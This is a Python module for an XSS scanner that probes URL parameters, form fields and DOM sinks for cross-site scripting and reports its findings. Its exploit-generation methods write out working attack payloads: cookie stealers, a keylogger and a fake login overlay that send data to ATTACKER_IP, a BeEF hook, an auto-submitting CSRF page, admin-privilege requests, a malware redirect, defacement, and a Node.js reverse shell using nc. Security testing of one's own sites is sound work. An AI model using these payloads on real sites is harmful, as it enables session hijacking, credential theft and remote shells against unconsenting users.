import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form
from ..payloads import (XSS_BASIC, XSS_BREAKOUT, XSS_JS_CONTEXT, XSS_WAF_BYPASS, 
                        XSS_POLYGLOTS, XSS_DOM_SINKS, XSS_DOM_SOURCES)

class XSSScanner(BaseScanner):
    MARKER = "xSs9t3st"

    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        vulns = []
        for url in urls:
            vulns.extend(self._url(url))
        for form in forms:
            vulns.extend(self._form(form))
        for url in urls:
            r = self.get(url)
            if r:
                vulns.extend(self._dom(url, r.text))
        return vulns

    def _url(self, url: str) -> list[Vulnerability]:
        vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        if not params:
            return vulns

        self.log(f"XSS → {url[:60]}...")

        for param in params:
            orig = params[param][0] if params[param] else ""
            
            marker = f"{self.MARKER}{abs(hash(param)) % 999}"
            r = self.get(self._inject(url, param, marker))
            if not r or marker not in r.text:
                continue

            self.log(f"  '{param}' reflects")
            
            context = self._detect_context(r.text, marker)
            payloads = self._get_payloads(context)

            for payload in payloads:
                r = self.get(self._inject(url, param, payload))
                if r and self._reflected(r.text, payload):
                    self.log(f"XSS: {param} ({context})", "vuln")
                    vulns.append(Vulnerability(
                        vuln_type=VulnType.XSS_REFLECTED,
                        severity=Severity.HIGH,
                        url=url,
                        param=param,
                        payload=payload,
                        evidence=self._extract(r.text, payload),
                        description=f"Reflected XSS in '{param}' ({context} context)",
                        impact="Session hijacking, credential theft, phishing, malware distribution, defacement.",
                        remediation="Context-aware output encoding. Implement CSP. Use httpOnly cookies.",
                        exploit=self._exploit_reflected(url, param),
                        cvss=6.1,
                        confidence=0.9,
                        request=self._inject(url, param, payload),
                    ))
                    break

        return vulns

    def _form(self, form: Form) -> list[Vulnerability]:
        vulns = []
        if not form.fields:
            return vulns

        self.log(f"XSS Form → {form.action[:50]}...")

        for field in form.fields:
            if field.field_type in ('submit', 'button', 'image', 'reset', 'password', 'file'):
                continue

            base = {f.name: f.value or 'test' for f in form.fields if f.name}
            
            marker = f"{self.MARKER}{abs(hash(field.name)) % 999}"
            data = base.copy()
            data[field.name] = marker
            
            r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")
            if not r or marker not in r.text:
                continue

            context = self._detect_context(r.text, marker)
            payloads = self._get_payloads(context)

            for payload in payloads:
                data = base.copy()
                data[field.name] = payload
                
                r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")
                if r and self._reflected(r.text, payload):
                    self.log(f"XSS Form: {field.name}", "vuln")
                    vulns.append(Vulnerability(
                        vuln_type=VulnType.XSS_REFLECTED,
                        severity=Severity.HIGH,
                        url=form.action,
                        param=field.name,
                        payload=payload,
                        evidence=self._extract(r.text, payload),
                        description=f"XSS in form field '{field.name}'",
                        impact="Session hijacking, credential theft.",
                        remediation="Output encoding. CSP headers.",
                        exploit=self._exploit_form(form, field.name, payload),
                        cvss=6.1,
                        confidence=0.9,
                    ))
                    break

        return vulns

    def _dom(self, url: str, content: str) -> list[Vulnerability]:
        vulns = []
        
        sources = []
        for name, pattern in XSS_DOM_SOURCES:
            if re.search(pattern, content, re.IGNORECASE):
                sources.append(name)

        for sink_name, pattern in XSS_DOM_SINKS:
            matches = list(re.finditer(pattern, content, re.IGNORECASE))
            if not matches:
                continue

            for match in matches:
                s = max(0, match.start() - 80)
                e = min(len(content), match.end() + 150)
                code = content[s:e].replace('\n', ' ').replace('\r', '').strip()

                has_source = len(sources) > 0
                sev = Severity.HIGH if has_source else Severity.MEDIUM
                
                if sink_name in ('eval', 'new Function'):
                    sev = Severity.CRITICAL if has_source else Severity.HIGH

                vulns.append(Vulnerability(
                    vuln_type=VulnType.XSS_DOM,
                    severity=sev,
                    url=url,
                    param=sink_name,
                    payload=None,
                    evidence=f"Code:\n{code[:300]}",
                    description=f"DOM XSS sink: {sink_name}" + (f"\nSources: {', '.join(sources[:5])}" if sources else ""),
                    impact=self._sink_impact(sink_name),
                    remediation=self._sink_fix(sink_name),
                    exploit=self._exploit_dom(sink_name, sources, url),
                    cvss=6.1 if has_source else 4.3,
                    confidence=0.75 if has_source else 0.5,
                ))
                self.log(f"DOM Sink: {sink_name}", "warn")
                break

        return vulns

    def _detect_context(self, text: str, marker: str) -> str:
        idx = text.find(marker)
        if idx == -1:
            return 'html'
        
        before = text[max(0, idx-200):idx].lower()
        
        if '<script' in before and '</script>' not in before[before.rfind('<script'):]:
            return 'js'
        if 'javascript:' in before:
            return 'js'
        
        last_lt = before.rfind('<')
        last_gt = before.rfind('>')
        if last_lt > last_gt:
            if '"' in before[last_lt:] and before[last_lt:].count('"') % 2 == 1:
                return 'attr_double'
            if "'" in before[last_lt:] and before[last_lt:].count("'") % 2 == 1:
                return 'attr_single'
            if re.search(r'on\w+\s*=\s*["\']?$', before):
                return 'js'
            return 'tag'
        
        if '<style' in before or 'style=' in before:
            return 'css'
        
        return 'html'

    def _get_payloads(self, context: str) -> list[str]:
        if context == 'js':
            payloads = XSS_JS_CONTEXT + XSS_BREAKOUT
        elif context in ('attr_double', 'attr_single', 'tag'):
            payloads = XSS_BREAKOUT + XSS_BASIC
        elif context == 'css':
            payloads = ['</style><script>alert(1)</script>']
        else:
            payloads = XSS_BASIC + XSS_BREAKOUT

        if self.config.aggressive:
            payloads = payloads + XSS_WAF_BYPASS + XSS_POLYGLOTS
        
        return payloads

    def _reflected(self, text: str, payload: str) -> bool:
        if payload in text:
            return True
        dangerous = ['<script', 'onerror=', 'onload=', 'onclick=', 'javascript:', '<img', '<svg', 'alert(']
        for d in dangerous:
            if d.lower() in payload.lower() and d.lower() in text.lower():
                return True
        return False

    def _extract(self, text: str, payload: str) -> str:
        idx = text.find(payload)
        if idx == -1:
            return "Payload reflected"
        s, e = max(0, idx-60), min(len(text), idx+len(payload)+60)
        return f"...{text[s:e]}..."

    def _inject(self, url: str, param: str, value: str) -> str:
        p = urlparse(url)
        params = parse_qs(p.query, keep_blank_values=True)
        params[param] = [value]
        return urlunparse((p.scheme, p.netloc, p.path, '', urlencode(params, doseq=True), ''))

    def _sink_impact(self, sink: str) -> str:
        impacts = {
            'eval': 'Direct JavaScript execution. Full control over page.',
            'new Function': 'Code execution via Function constructor.',
            'innerHTML': 'HTML injection. Can inject scripts via event handlers.',
            'document.write': 'Full page takeover possible.',
            'location': 'Open redirect or javascript: protocol execution.',
            'jQuery.html()': 'HTML injection via jQuery.',
        }
        return impacts.get(sink, 'Potential script execution if user input reaches this sink.')

    def _sink_fix(self, sink: str) -> str:
        fixes = {
            'eval': 'Never use eval() with user input. Use JSON.parse() for JSON.',
            'innerHTML': 'Use textContent or createElement. Sanitize with DOMPurify.',
            'document.write': 'Avoid document.write. Use DOM manipulation.',
            'jQuery.html()': 'Use .text() instead of .html(). Sanitize input.',
            'location': 'Validate URLs against whitelist. Never use user input directly.',
        }
        return fixes.get(sink, f'Avoid {sink} with user input. Sanitize with DOMPurify.')

    def _exploit_reflected(self, url: str, param: str) -> str:
        parsed = urlparse(url)
        return f"""# Reflected XSS - Parameter: {param}
# Vulnerable URL: {url}

# ===== COOKIE STEALER =====
# 1. Set up listener: nc -lvnp 8888
# 2. Send this URL to victim:
{self._inject(url, param, "<script>new Image().src='http://ATTACKER_IP:8888/steal?c='+document.cookie</script>")}

# URL-encoded version (for sharing):
{self._inject(url, param, "%3Cscript%3Enew%20Image().src%3D'http%3A%2F%2FATTACKER_IP%3A8888%2Fsteal%3Fc%3D'%2Bdocument.cookie%3C%2Fscript%3E")}

# ===== KEYLOGGER =====
{self._inject(url, param, "<script>document.onkeypress=function(e){new Image().src='http://ATTACKER_IP:8888/log?k='+e.key}</script>")}

# ===== SESSION HIJACKER (with fetch) =====
{self._inject(url, param, "<script>fetch('http://ATTACKER_IP:8888/?c='+document.cookie)</script>")}

# ===== PHISHING OVERLAY =====
{self._inject(url, param, '<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#fff;z-index:9999;padding:50px"><h1>Session Expired</h1><form action="http://ATTACKER_IP:8888/phish" method="POST"><input name="user" placeholder="Username" style="display:block;margin:10px;padding:10px"><input name="pass" type="password" placeholder="Password" style="display:block;margin:10px;padding:10px"><button style="padding:10px 20px">Login</button></form></div>')}

# ===== ADMIN ACTION (CSRF via XSS) =====
{self._inject(url, param, "<script>fetch('/admin/delete_user?id=1')</script>")}
{self._inject(url, param, "<script>fetch('/admin/make_admin',{method:'POST',body:'user_id=ATTACKER_ID'})</script>")}

# ===== REDIRECT TO MALICIOUS SITE =====
{self._inject(url, param, "<script>location='http://ATTACKER_IP/malware.exe'</script>")}

# ===== DEFACEMENT =====
{self._inject(url, param, "<script>document.body.innerHTML='<h1 style=color:red;font-size:72px;text-align:center;margin-top:200px>HACKED</h1>'</script>")}

# ===== BEEF HOOK (Browser Exploitation Framework) =====
{self._inject(url, param, "<script src='http://ATTACKER_IP:3000/hook.js'></script>")}

# ===== TEST PAYLOADS =====
curl.exe "{self._inject(url, param, '<script>alert(1)</script>')}"
curl.exe "{self._inject(url, param, '<img src=x onerror=alert(1)>')}"
curl.exe "{self._inject(url, param, '<svg onload=alert(1)>')}"
"""

    def _exploit_form(self, form: Form, field: str, payload: str) -> str:
        method = form.method.upper()
        all_fields = {f.name: f.value or 'test' for f in form.fields if f.name}
        
        return f"""# Form-based XSS
# URL: {form.action}
# Method: {method}
# Vulnerable field: {field}

# ===== DIRECT TEST =====
curl.exe -X {method} "{form.action}" -d "{field}={payload.replace('"', '%22')}"

# ===== STORED XSS (if input is saved) =====
curl.exe -X {method} "{form.action}" -d "{field}=<script>new Image().src='http://ATTACKER_IP:8888/?c='+document.cookie</script>"

# ===== CSRF + XSS COMBO =====
# Create malicious HTML page and send to victim:
<html>
<body>
<form action="{form.action}" method="{method}" id="xss">
  <input type="hidden" name="{field}" value="<script>fetch('http://ATTACKER_IP:8888/?c='+document.cookie)</script>">
</form>
<script>document.getElementById('xss').submit()</script>
</body>
</html>

# ===== XSS POLYGLOT (if filters exist) =====
curl.exe -X {method} "{form.action}" -d "{field}=jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>"

# ===== PYTHON EXPLOIT =====
import requests
payload = '<script>alert(document.cookie)</script>'
r = requests.{method.lower()}('{form.action}', data={{'{field}': payload}})
print(r.text)
"""

    def _exploit_dom(self, sink: str, sources: list, url: str = "") -> str:
        examples = {
            'innerHTML': f'''# DOM XSS via innerHTML
# Sink: element.innerHTML = userInput

# Test with URL hash:
{url}#<img src=x onerror=alert(document.cookie)>

# Test with URL parameter:
{url}?param=<img src=x onerror=alert(1)>

# Encoded payload:
{url}#%3Cimg%20src%3Dx%20onerror%3Dalert(document.cookie)%3E

# Cookie stealer:
{url}#<img src=x onerror="fetch('http://ATTACKER_IP:8888/?c='+document.cookie)">''',

            'eval': f'''# DOM XSS via eval()
# Sink: eval(userInput)

# Direct execution:
{url}?code=alert(document.cookie)

# Cookie stealer:
{url}?code=fetch('http://ATTACKER_IP:8888/?c='+document.cookie)

# Reverse shell (if Node.js):
{url}?code=require('child_process').exec('nc ATTACKER_IP 4444 -e /bin/bash')''',

            'jQuery.html()': f'''# DOM XSS via jQuery .html()
# Sink: $('#element').html(userInput)

# Test with hash:
{url}#<img src=x onerror=alert(1)>

# Cookie stealer:
{url}#<img src=x onerror="new Image().src='http://ATTACKER_IP:8888/?c='+document.cookie">''',

            'document.write': f'''# DOM XSS via document.write()
# Sink: document.write(userInput)

# Direct injection:
{url}?input=<script>alert(document.cookie)</script>

# Breaking out:
{url}?input=</title><script>alert(1)</script>''',

            'location': f'''# DOM XSS via location assignment
# Sink: location = userInput

# JavaScript protocol:
{url}?redirect=javascript:alert(document.cookie)

# Data URI:
{url}?redirect=data:text/html,<script>alert(1)</script>

# Cookie stealer:
{url}?redirect=javascript:fetch('http://ATTACKER_IP:8888/?c='+document.cookie)''',

            'postMessage': f'''# DOM XSS via postMessage
# Sink: receiving window.postMessage without origin check

# Create attacker page:
<html>
<body>
<iframe src="{url}" id="target"></iframe>
<script>
// Wait for iframe to load
setTimeout(function(){{
    document.getElementById('target').contentWindow.postMessage(
        '<img src=x onerror=alert(document.cookie)>',
        '*'
    );
}}, 2000);
</script>
</body>
</html>''',
        }
        
        base = examples.get(sink, f'''# DOM XSS via {sink}
# Manual analysis required

# 1. Find where {sink} is used in JavaScript
# 2. Trace data flow from source to sink
# 3. Sources detected: {', '.join(sources) if sources else 'None'}

# Common test payloads:
{url}#<img src=x onerror=alert(1)>
{url}?param=<script>alert(1)</script>
{url}#javascript:alert(1)''')

        return base + f'''

# ===== SOURCES DETECTED =====
{chr(10).join(['# - ' + s for s in sources]) if sources else '# None detected - manual code review needed'}

# ===== MANUAL TESTING =====
# 1. Open browser DevTools (F12)
# 2. Search for "{sink}" in Sources tab
# 3. Set breakpoint and trace input flow
# 4. Test payloads via detected sources
'''
